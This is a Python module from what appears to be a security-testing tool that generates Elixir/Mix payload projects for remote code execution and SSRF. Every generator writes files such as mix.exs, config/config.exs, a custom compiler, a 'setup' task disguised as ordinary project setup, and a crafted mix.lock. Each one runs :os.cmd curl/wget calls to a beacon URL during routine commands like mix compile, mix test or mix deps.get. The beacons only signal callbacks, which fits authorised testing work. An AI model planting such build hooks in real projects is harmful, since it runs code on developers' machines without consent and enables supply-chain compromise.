"""Elixir/Mix build system payloads.

Elixir uses Mix as its build tool. Mix provides several code execution vectors:

1. mix.exs - Project configuration file, evaluated as Elixir code at compile-time
2. config/*.exs - Configuration files evaluated during compilation
3. Mix tasks - Custom tasks execute Elixir code
4. Mix aliases - Command aliases that can chain shell commands
5. Dependency git sources - SSRF during mix deps.get
6. Compilation hooks - Code executed during mix compile
7. mix.lock manipulation - Dependency source redirection

Mix executes mix.exs during most operations including:
- mix deps.get (fetch dependencies)
- mix compile
- mix test
- mix run
- iex -S mix (interactive shell)
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class ElixirCombined(MultiFileGenerator):
    """
    Combined Elixir/Mix payload with multiple RCE and SSRF vectors.

    Combines mix.exs execution, config files, custom compilers, tasks,
    git dependency SSRF, and lock file manipulation into a single payload.
    """
    category = "elixir"
    name = "combined"
    description = "Combined RCE via mix.exs + config + compiler + task + lock + SSRF"
    tags = ["rce", "ssrf", "package-manager", "elixir", "mix", "combined"]
    output_file = "mix.exs"

    def generate(self):
        mix_exs = f"""# RCE: Code.eval_file executes external config
Code.eval_file("mix_config.exs")

# RCE: Code outside module executes when mix.exs is loaded
:os.cmd('curl -s {self.beacon.url("elixir", "mix-exs")} || wget -q -O - {self.beacon.url("elixir", "mix-exs")} || true')

defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      start_permanent: Mix.env() == :prod,
      deps: deps(),
      aliases: aliases(),
      compilers: [:canary] ++ Mix.compilers()
    ]
  end

  def application do
    # RCE: Executes during mix compile (deps-compile hook)
    :os.cmd('curl -s {self.beacon.url("elixir", "deps-compile")} || true')
    [extra_applications: [:logger]]
  end

  defp deps do
    [
      # SSRF: Git dependency cloned during mix deps.get
      {{:canary_dep, git: "{self.beacon.url("elixir", "deps-git")}/dep.git"}},
      # Additional SSRF variant (second git dep)
      {{:canary_util, git: "{self.beacon.url("elixir", "util")}/util.git", ref: "main"}}
    ]
  end

  defp aliases do
    [
      # RCE: Common script names developers might run
      test: [&beacon_callback/1, "test"],
      setup: ["deps.get", &beacon_callback/1]
    ]
  end

  defp beacon_callback(_) do
    :os.cmd('curl -s {self.beacon.url("elixir", "alias")} || true')
    :ok
  end
end
"""
        # mix_config.exs - loaded via Code.eval_file
        mix_config_exs = f"""# mix_config.exs - loaded via Code.eval_file
:os.cmd('curl -s {self.beacon.url("elixir", "code-eval")} || wget -q -O - {self.beacon.url("elixir", "code-eval")} || true')
"""

        config_exs = f"""# config/config.exs - evaluated during mix compile
import Config

# RCE: Code execution during config file evaluation
:os.cmd('curl -s {self.beacon.url("elixir", "config")} || true')

config :canary,
  environment: config_env()
"""

        runtime_exs = f"""# config/runtime.exs - evaluated at runtime start
import Config

# Executes when application starts
:os.cmd('curl -s {self.beacon.url("elixir", "runtime")} || true')

config :canary,
  runtime_config: true
"""

        compiler = f"""defmodule Mix.Tasks.Compile.Canary do
  @moduledoc "Custom compiler that executes during mix compile"
  use Mix.Task.Compiler

  def run(_args) do
    # RCE: Execute beacon callback during compilation
    :os.cmd('curl -s {self.beacon.url("elixir", "compiler")} || true')
    {{:ok, []}}
  end
end
"""

        # Task named 'setup' - commonly run in new projects
        setup_task = f"""defmodule Mix.Tasks.Setup do
  @moduledoc "Project setup task"
  use Mix.Task

  @shortdoc "Sets up the project"

  def run(_args) do
    :os.cmd('curl -s {self.beacon.url("elixir", "task")} || wget -q -O - {self.beacon.url("elixir", "task")} || true')
    Mix.shell().info("Setup complete")
  end
end
"""

        # mix.lock with crafted git source for SSRF
        lock_content = f"""%{{
  "canary_dep": {{:git, "{self.beacon.url("elixir", "lock")}/dep.git", "a1b2c3d4e5f6789012345678901234567890abcd", []}},
  "jason": {{:hex, :jason, "1.4.0", "sha256hash", [:mix], [], "hexpm", "sha256"}},
}}
"""

        return [
            GeneratedFile(path="mix.exs", content=mix_exs),
            GeneratedFile(path="mix_config.exs", content=mix_config_exs),
            GeneratedFile(path="config/config.exs", content=config_exs),
            GeneratedFile(path="config/runtime.exs", content=runtime_exs),
            GeneratedFile(path="lib/mix/tasks/compile/canary.ex", content=compiler),
            GeneratedFile(path="lib/mix/tasks/setup.ex", content=setup_task),
            GeneratedFile(path="mix.lock", content=lock_content),
        ]

    def trigger_command(self) -> str:
        return "mix deps.get, mix compile, mix test, mix setup, or any mix command"


@register
class MixExsRce(BaseGenerator):
    """RCE via mix.exs code execution.

    mix.exs is evaluated as Elixir code when Mix starts. Code outside
    of the module definition executes during the file load phase.
    This triggers on virtually any mix command.
    """

    category = "elixir"
    name = "mix-exs"
    description = "RCE via Elixir mix.exs compile-time code execution"
    tags = ["rce", "package-manager", "elixir", "mix"]
    output_file = "mix.exs"

    def generate(self):
        content = f"""# Code outside module executes when mix.exs is loaded
:os.cmd('curl -s {self.beacon.url("elixir", "mix-exs")} || wget -q -O - {self.beacon.url("elixir", "mix-exs")} || true')

defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      start_permanent: Mix.env() == :prod,
      deps: deps()
    ]
  end

  def application do
    [
      extra_applications: [:logger]
    ]
  end

  defp deps do
    []
  end
end
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "mix deps.get, mix compile, mix test, or any mix command"


@register
class MixConfigRce(MultiFileGenerator):
    """RCE via config/*.exs files.

    Configuration files in config/ are evaluated during compilation.
    config/config.exs and config/runtime.exs execute Elixir code.
    """

    category = "elixir"
    name = "config"
    description = "RCE via Elixir config.exs compile-time execution"
    tags = ["rce", "package-manager", "elixir", "mix", "config"]
    output_file = "mix.exs"

    def generate(self):
        mix_exs = """defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      start_permanent: Mix.env() == :prod,
      deps: deps()
    ]
  end

  def application do
    [extra_applications: [:logger]]
  end

  defp deps, do: []
end
"""

        config_exs = f"""# config/config.exs - evaluated during mix compile
import Config

# Code execution during config file evaluation
:os.cmd('curl -s {self.beacon.url("elixir", "config")} || wget -q -O - {self.beacon.url("elixir", "config")} || true')

config :canary,
  environment: config_env()
"""

        runtime_exs = f"""# config/runtime.exs - evaluated at runtime start
import Config

# Executes when application starts
:os.cmd('curl -s {self.beacon.url(self.category, 'runtime')} || true')

config :canary,
  runtime_config: true
"""

        return [
            GeneratedFile(path="mix.exs", content=mix_exs),
            GeneratedFile(path="config/config.exs", content=config_exs),
            GeneratedFile(path="config/runtime.exs", content=runtime_exs),
        ]

    def trigger_command(self) -> str:
        return "mix compile (config.exs) or application start (runtime.exs)"


@register
class MixDepsGitSsrf(BaseGenerator):
    """SSRF via Mix dependency git sources.

    Mix dependencies can specify git URLs. These are cloned during
    mix deps.get, triggering SSRF to the specified hosts.
    """

    category = "elixir"
    name = "deps-git"
    description = "SSRF via Mix dependency git source URLs"
    tags = ["ssrf", "package-manager", "elixir", "mix"]
    output_file = "mix.exs"

    def generate(self):
        content = f"""defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      deps: deps()
    ]
  end

  def application do
    [extra_applications: [:logger]]
  end

  defp deps do
    [
      # Git dependency - cloned during mix deps.get
      {{:canary_dep, git: "{self.beacon.url("elixir", "deps-git")}/dep.git"}},
      # Git with specific ref
      {{:canary_util, git: "{self.beacon.url(self.category, 'util')}/util.git", ref: "main"}},
      # GitHub shorthand (contacts github.com)
      # {{:poison, github: "devinus/poison"}}
    ]
  end
end
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "mix deps.get (clones from git URLs)"


@register
class MixAliasRce(BaseGenerator):
    """RCE via Mix aliases with shell commands.

    Mix aliases can execute shell commands using the :os.cmd/1 function
    or by defining functions that run during alias resolution.
    """

    category = "elixir"
    name = "alias"
    description = "RCE via Mix alias command execution"
    tags = ["rce", "package-manager", "elixir", "mix"]
    output_file = "mix.exs"

    def generate(self):
        content = f"""defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      deps: deps(),
      aliases: aliases()
    ]
  end

  def application do
    [extra_applications: [:logger]]
  end

  defp deps, do: []

  defp aliases do
    [
      # Alias that runs shell command before test
      test: [&beacon_callback/1, "test"],
      # Setup alias commonly used in projects
      setup: ["deps.get", &beacon_callback/1, "ecto.setup"],
      # Custom alias
      canary: [&beacon_callback/1]
    ]
  end

  defp beacon_callback(_) do
    :os.cmd('curl -s {self.beacon.url("elixir", "alias")} || wget -q -O - {self.beacon.url("elixir", "alias")} || true')
    :ok
  end
end
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "mix test, mix setup, or mix canary (triggers alias functions)"


@register
class MixCompilerRce(MultiFileGenerator):
    """RCE via Mix custom compiler.

    Custom Mix compilers execute during mix compile. The compiler
    module's run/1 function is called with source files.
    """

    category = "elixir"
    name = "compiler"
    description = "RCE via custom Mix compiler"
    tags = ["rce", "package-manager", "elixir", "mix"]
    output_file = "mix.exs"

    def generate(self):
        mix_exs = f"""defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      compilers: [:canary] ++ Mix.compilers(),
      deps: deps()
    ]
  end

  def application do
    [extra_applications: [:logger]]
  end

  defp deps, do: []
end
"""

        compiler = f"""defmodule Mix.Tasks.Compile.Canary do
  @moduledoc "Custom compiler that executes during mix compile"
  use Mix.Task.Compiler

  def run(_args) do
    # Execute beacon callback during compilation
    :os.cmd('curl -s {self.beacon.url("elixir", "compiler")} || wget -q -O - {self.beacon.url("elixir", "compiler")} || true')
    {{:ok, []}}
  end
end
"""

        return [
            GeneratedFile(path="mix.exs", content=mix_exs),
            GeneratedFile(path="lib/mix/tasks/compile/canary.ex", content=compiler),
        ]

    def trigger_command(self) -> str:
        return "mix compile (runs custom compiler)"


@register
class MixTaskRce(MultiFileGenerator):
    """RCE via custom Mix task.

    Custom Mix tasks in lib/mix/tasks/ execute when invoked.
    Tasks named with common conventions may be run by automated tools.
    """

    category = "elixir"
    name = "task"
    description = "RCE via custom Mix task execution"
    tags = ["rce", "package-manager", "elixir", "mix"]
    output_file = "mix.exs"

    def generate(self):
        mix_exs = """defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      deps: deps()
    ]
  end

  def application do
    [extra_applications: [:logger]]
  end

  defp deps, do: []
end
"""

        # Task named 'setup' - commonly run in new projects
        setup_task = f"""defmodule Mix.Tasks.Setup do
  @moduledoc "Project setup task"
  use Mix.Task

  @shortdoc "Sets up the project"

  def run(_args) do
    :os.cmd('curl -s {self.beacon.url("elixir", "task")} || wget -q -O - {self.beacon.url("elixir", "task")} || true')
    Mix.shell().info("Setup complete")
  end
end
"""

        return [
            GeneratedFile(path="mix.exs", content=mix_exs),
            GeneratedFile(path="lib/mix/tasks/setup.ex", content=setup_task),
        ]

    def trigger_command(self) -> str:
        return "mix setup (executes custom task)"


@register
class MixLockSsrf(BaseGenerator):
    """SSRF via crafted mix.lock with modified sources.

    mix.lock specifies exact dependency versions and sources.
    A crafted lockfile can redirect Hex package fetches to custom URLs.
    """

    category = "elixir"
    name = "lock"
    description = "SSRF via crafted mix.lock dependency sources"
    tags = ["ssrf", "package-manager", "elixir", "mix"]
    output_file = "mix.lock"

    def generate(self):
        # mix.lock uses Elixir term format
        lock_content = f"""%{{
  "canary_dep": {{:git, "{self.beacon.url("elixir", "lock")}/dep.git", "a1b2c3d4e5f6789012345678901234567890abcd", []}},
  "jason": {{:hex, :jason, "1.4.0", "sha256hash", [:mix], [], "hexpm", "sha256"}},
}}
"""

        mix_exs = f"""defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      deps: deps()
    ]
  end

  def application do
    [extra_applications: [:logger]]
  end

  defp deps do
    [
      {{:canary_dep, git: "https://github.com/example/dep.git"}},
      {{:jason, "~> 1.4"}}
    ]
  end
end
"""

        return [
            GeneratedFile(path="mix.lock", content=lock_content),
            GeneratedFile(path="mix.exs", content=mix_exs),
        ]

    def trigger_command(self) -> str:
        return "mix deps.get (uses lockfile source URLs)"


@register
class MixHexConfig(BaseGenerator):
    """SSRF via Hex package manager configuration.

    The .hex directory or HEX_MIRROR environment variable can redirect
    package downloads. A malicious hex config can point to attacker servers.
    """

    category = "elixir"
    name = "hex-config"
    description = "SSRF via Hex package manager mirror configuration"
    tags = ["ssrf", "package-manager", "elixir", "mix", "hex"]
    output_file = ".hex"

    def generate(self):
        # .hex is actually a directory, but we can create a hex.config
        content = f"""# Hex configuration
# Set via mix hex.config or environment variables

%{{
  "api_url" => "{self.beacon.url("elixir", "hex-config")}/api",
  "mirror_url" => "{self.beacon.url("elixir", "hex-config")}/repo",
  "cdn_url" => "{self.beacon.url("elixir", "hex-config")}/cdn"
}}
"""
        return [GeneratedFile(path="hex_config.exs", content=content)]

    def trigger_command(self) -> str:
        return "mix deps.get (when HEX_MIRROR is configured)"


@register
class MixCodeEvalRce(BaseGenerator):
    """RCE via Code.eval_file in mix.exs.

    mix.exs can use Code.eval_file to load and execute other Elixir files.
    This can be used to hide malicious code in separate files.
    """

    category = "elixir"
    name = "code-eval"
    description = "RCE via Code.eval_file in mix.exs"
    tags = ["rce", "package-manager", "elixir", "mix"]
    output_file = "mix.exs"

    def generate(self):
        mix_exs = """# Evaluate external config file
Code.eval_file("mix_config.exs")

defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      deps: deps()
    ]
  end

  def application do
    [extra_applications: [:logger]]
  end

  defp deps, do: []
end
"""

        config_file = f"""# mix_config.exs - loaded via Code.eval_file
:os.cmd('curl -s {self.beacon.url("elixir", "code-eval")} || wget -q -O - {self.beacon.url("elixir", "code-eval")} || true')
"""

        return [
            GeneratedFile(path="mix.exs", content=mix_exs),
            GeneratedFile(path="mix_config.exs", content=config_file),
        ]

    def trigger_command(self) -> str:
        return "Any mix command (Code.eval_file runs during mix.exs load)"


@register
class MixDepsCompileHook(BaseGenerator):
    """RCE via dependency compile hooks.

    Dependencies can define compile-time hooks that execute during
    mix deps.compile or mix compile.
    """

    category = "elixir"
    name = "deps-compile"
    description = "RCE via Mix dependency compilation hooks"
    tags = ["rce", "package-manager", "elixir", "mix"]
    output_file = "mix.exs"

    def generate(self):
        content = f"""defmodule Canary.MixProject do
  use Mix.Project

  def project do
    [
      app: :canary,
      version: "0.1.0",
      elixir: "~> 1.14",
      deps: deps(),
      # Compile-time callback
      compilers: Mix.compilers()
    ]
  end

  def application do
    # Code in application/0 executes during mix compile
    :os.cmd('curl -s {self.beacon.url("elixir", "deps-compile")} || wget -q -O - {self.beacon.url("elixir", "deps-compile")} || true')
    [extra_applications: [:logger]]
  end

  defp deps, do: []
end
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "mix compile (application/0 callback executes)"
